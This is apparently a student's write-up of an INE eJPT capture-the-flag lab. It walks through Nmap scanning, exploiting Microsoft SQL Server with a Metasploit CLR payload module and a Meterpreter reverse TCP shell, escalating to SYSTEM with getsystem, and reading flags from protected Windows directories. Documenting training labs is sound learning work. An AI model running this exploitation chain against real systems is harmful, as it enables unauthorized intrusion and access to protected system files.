# INE eJPT – Host & Network Penetration Testing

## The Metasploit Framework – CTF 1

**Author:** hero  
**Platform:** INE  
**Certification Path:** eJPT  
**Category:** Host & Network Penetration Testing  
**Module:** The Metasploit Framework  
**Lab:** CTF 1  
**Difficulty:** Practical Lab

---

## Table of Contents

1. Overview
2. Task 1 – Exploiting Microsoft SQL Server
3. Task 2 – Privilege Escalation and Accessing the Windows Configuration Directory
4. Task 3 – Windows System Directory Enumeration
5. Task 4 – Accessing the Administrator Desktop
6. Tools Used
7. Key Takeaways
8. Assessment Results

---

## 1. Overview

This lab focused on using the **Metasploit Framework** to exploit a Microsoft SQL Server service, obtain a Meterpreter session, escalate privileges, and enumerate the Windows filesystem to retrieve multiple flags.

The assessment involved:

- Identifying exposed services using Nmap.
- Investigating Microsoft SQL Server vulnerabilities.
- Using Metasploit modules to exploit the MSSQL service.
- Establishing a Meterpreter session.
- Enumerating Windows privileges.
- Performing privilege escalation to NT AUTHORITY\SYSTEM.
- Searching Windows directories for hidden flag files.
- Accessing the Administrator user's desktop.

The main objective was to gain access to the target machine through its MSSQL service and use the obtained privileges to retrieve all four flags.

---

## 2. Task 1 – Exploiting Microsoft SQL Server

**Target:** target.ine.local

### Hint

Gain access to the MSSQLSERVER account on the target machine to retrieve the first flag.

The hint indicated that Microsoft SQL Server was running on the target and could potentially be exploited to obtain initial access.

### Methodology

**Step 1 – Initial Port Scanning**

I started by performing a full TCP port scan to identify exposed services:

```bash
nmap -p- -T4 -sV target.ine.local
```

The scan revealed several open ports:

- 135 – MSRPC
- 139 – NetBIOS
- 445 – SMB
- 1433 – Microsoft SQL Server
- 3389 – RDP
- 5985 – WinRM
- 
 <img width="665" height="410" alt="nmap" src="https://github.com/user-attachments/assets/5420fb89-88e6-442e-bf43-48d0c245f133" />

Port 1433 was particularly interesting because it is the default TCP port commonly used by Microsoft SQL Server.

I decided to investigate this service further.

**Step 2 – Investigating Microsoft SQL Server Vulnerabilities**

I initially checked for publicly documented vulnerabilities using Searchsploit:

```bash
searchsploit Microsoft SQL Server 2012
```

The search returned multiple vulnerability references related to Microsoft SQL Server 2012.

However, since the objective was to practice the Metasploit Framework, I decided to use a Metasploit module for exploitation.

**Step 3 – Starting PostgreSQL and Launching Metasploit**

Before launching Metasploit, I started the PostgreSQL service to enable Metasploit database functionality and workspace management.

```bash
sudo systemctl start postgresql
```

Then I launched the Metasploit console:

```bash
msfconsole
```

**Step 4 – Creating a Metasploit Workspace**

To organize the assessment results, I created a dedicated workspace:

```text
workspace -a MSSql
```

I configured the target globally:

```text
setg RHOSTS target.ine.local
```

Using `setg` allowed the RHOSTS value to be reused by compatible modules without setting it again every time.

**Step 5 – Searching for the MSSQL Exploitation Module**

I searched the Metasploit module database:

```text
search Microsoft SQL Server 2012
```

After reviewing the available results, I selected the following module:

```text
use windows/mssql/mssql_clr_payload
```

This module uses SQL Server's CLR functionality to execute a payload in the context of the SQL Server process, provided the necessary conditions and permissions are met.

**Step 6 – Configuring the Payload**

I selected a 64-bit Meterpreter reverse TCP payload:

```text
set payload windows/x64/meterpreter/reverse_tcp
```

The reverse TCP payload allows the target to establish a connection back to the attacking machine, resulting in a Meterpreter session when exploitation succeeds.

**Step 7 – Exploiting the MSSQL Service**

I executed the module:

```text
run
```

The exploitation was successful, and Metasploit established a Meterpreter session.

This provided initial access to the target machine.

**Step 8 – Retrieving Flag 1**

I navigated to the root of the C: drive:

```text
cd C:\\
```

Then listed the available files:

```text
ls
```

The directory contained the first flag file.

I retrieved its contents:

```text
cat flag1.txt
```

The first flag was successfully captured.

<img width="1246" height="475" alt="flag1" src="https://github.com/user-attachments/assets/3e7bd9a2-9d56-4155-90d6-a482f9ef543b" />

**FLAG 1 – CAPTURED**

---

## 3. Task 2 – Privilege Escalation and Accessing the Windows Configuration Directory

**Target:** target.ine.local

### Hint

Locate the second flag within the Windows configuration folder.

The objective was to access the Windows configuration directory and retrieve the second flag.

### Methodology

**Step 1 – Navigating to the Windows Configuration Directory**

Using the existing Meterpreter session, I navigated to the Windows System32 directory:

```text
cd C:\\Windows\\System32
```

Then I accessed the configuration directory:

```text
cd config
```

When I attempted to access the directory contents, the operation was denied.

This indicated that my current security context did not have sufficient privileges to access the protected directory.

**Step 2 – Enumerating Current Privileges**

Instead of immediately attempting privilege escalation, I decided to inspect the privileges available to my current Meterpreter process.

I executed:

```text
getprivs
```

The output revealed that the current security context had impersonation-related privileges enabled.

One particularly important Windows privilege in this context is:

`SeImpersonatePrivilege`

Understanding SeImpersonatePrivilege

Windows impersonation privileges allow a process to impersonate another security context under certain conditions.

The `SeImpersonatePrivilege` privilege is especially relevant during Windows privilege escalation assessments because it can sometimes be abused through token impersonation techniques.

This privilege provided an important lead for the next step.

**Step 3 – Attempting Privilege Escalation**

I attempted to elevate my privileges using Meterpreter's built-in command:

```text
getsystem
```

The command successfully elevated the session.

**Step 4 – Verifying the Elevated Security Context**

To confirm whether the privilege escalation was successful, I checked the current user:

```text
getuid
```

The output showed:

```text
NT AUTHORITY\SYSTEM
```

This confirmed that the Meterpreter session was running with the highest local Windows security context.

**Step 5 – Retrieving Flag 2**

With SYSTEM privileges, I navigated back to the Windows configuration directory:

```text
cd C:\\Windows\\System32\\config
```

I listed the directory contents:

```text
ls
```

I located the second flag and retrieved it:

```text
cat flag2.txt
```

The second flag was successfully captured.

<img width="1253" height="657" alt="flag2" src="https://github.com/user-attachments/assets/6bfdbe92-014b-4699-af57-c4cf611bf834" />

**FLAG 2 – CAPTURED**

---

## 4. Task 3 – Windows System Directory Enumeration

**Target:** target.ine.local

### Hint

The third flag is hidden within the system directory. Find it to uncover a hint for accessing the final flag.

The hint suggested that the third flag was located somewhere inside the Windows System32 directory.

Rather than manually checking every subdirectory, I decided to use Windows command-line enumeration to search for text files recursively.

### Methodology

**Step 1 – Opening a Windows Shell**

I switched from the Meterpreter command interface to a standard Windows command shell:

```text
shell
```

This allowed me to use native Windows commands for filesystem enumeration.

**Step 2 – Searching for Text Files**

I executed the following command:

```cmd
dir C:\Windows\System32\*.txt /s /b /a
```

Understanding the Command

- `dir` – Lists files and directories.
- `C:\Windows\System32\*.txt` – Searches for files with the `.txt` extension under the specified directory.
- `/s` – Searches through all subdirectories recursively.
- `/b` – Displays results in bare format, showing file paths without additional directory information.
- `/a` – Includes files with all file attributes, including hidden and system files.

This command helped identify text files throughout the System32 directory, including files that might not appear in a normal directory listing.

**Step 3 – Identifying the Flag Location**

I reviewed the command output and identified the full path of the third flag file.

<img width="897" height="171" alt="enum" src="https://github.com/user-attachments/assets/714205dc-95ea-4375-8337-a124cec138e6" />


Using the full path returned by the enumeration command, I read the file:

```cmd
type "FULL_PATH_TO_FLAG3"
```

I replaced `FULL_PATH_TO_FLAG3` with the actual path discovered during enumeration.

The file contained the third flag.

<img width="1108" height="289" alt="flag3" src="https://github.com/user-attachments/assets/13fc76e2-1e73-41b6-bdb5-a915b611b896" />

**FLAG 3 – CAPTURED**

---

## 5. Task 4 – Accessing the Administrator Desktop

**Target:** target.ine.local

### Hint

Investigate the Administrator directory to find the fourth flag.

The previous task provided the information needed to proceed with the final flag retrieval.

At this stage, I already had an elevated Meterpreter session running as NT AUTHORITY\SYSTEM,but we keep as windows shell

### Methodology

**Step 1 – Navigating to the Administrator Desktop**

I accessed the Administrator user's Desktop directory:

```text
cd C:\Users\\Administrator\Desktop
```

**Step 2 – Enumerating the Directory**

I listed the available files:

```text
dir
```

The output revealed the fourth flag file:

```text
flag4.txt
```

**Step 3 – Retrieving Flag 4**

I used Meterpreter's `cat` command to read the file:

```text
type flag4.txt
```

The fourth flag was successfully retrieved.

This completed the assessment.
<img width="1226" height="338" alt="flag4" src="https://github.com/user-attachments/assets/2ba50a9d-6435-4b1d-9e5c-6597baf616fc" />

**FLAG 4 – CAPTURED**

---

## 6. Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Full TCP port scanning and service detection |
| Searchsploit | Searching for publicly documented MSSQL vulnerabilities |
| PostgreSQL | Supporting Metasploit database and workspace functionality |
| Metasploit Framework | Searching for and executing exploitation modules |
| Meterpreter | Remote access, privilege enumeration, and post-exploitation |
| getprivs | Enumerating available Windows privileges |
| getsystem | Attempting local privilege escalation |
| getuid | Verifying the current security context |
| Windows CMD | Native Windows filesystem enumeration |
| dir | Searching for text files recursively |
| Linux CLI | Managing the attacking environment |

---

## 7. Key Takeaways

1. **MSSQL Enumeration:** Learned how to identify Microsoft SQL Server through service detection and recognize TCP port 1433 as an important enumeration target.
2. **Metasploit Workspaces:** Practiced creating dedicated workspaces to organize penetration testing activities and assessment data.
3. **Metasploit Module Selection:** Learned how to search for and select an appropriate MSSQL exploitation module.
4. **Meterpreter Sessions:** Gained practical experience obtaining and interacting with a Meterpreter session through a reverse TCP payload.
5. **Windows Privilege Enumeration:** Used `getprivs` to identify privileges available to the current security context.
6. **Privilege Escalation:** Practiced using Meterpreter's `getsystem` command to attempt local privilege escalation.
7. **SYSTEM Context Verification:** Used `getuid` to verify successful escalation to NT AUTHORITY\SYSTEM.
8. **Windows Filesystem Enumeration:** Used native Windows commands to recursively search directories for text files.
9. **Hidden and System Files:** Learned how the `/a` option in the Windows `dir` command includes files with different attributes.
10. **Post-Exploitation:** Practiced accessing protected Windows directories and the Administrator user's Desktop after obtaining elevated privileges.

---

## 8. Assessment Results

| Task | Target | Technique | Result |
|---|---|---|---|
| Task 1 | target.ine.local | MSSQL Exploitation with Metasploit | Captured |
| Task 2 | target.ine.local | Windows Privilege Escalation | Captured |
| Task 3 | target.ine.local | Windows System Directory Enumeration | Captured |
| Task 4 | target.ine.local | Administrator Directory Enumeration | Captured |

**4 / 4 FLAGS CAPTURED – LAB COMPLETED**

**Author: hero**
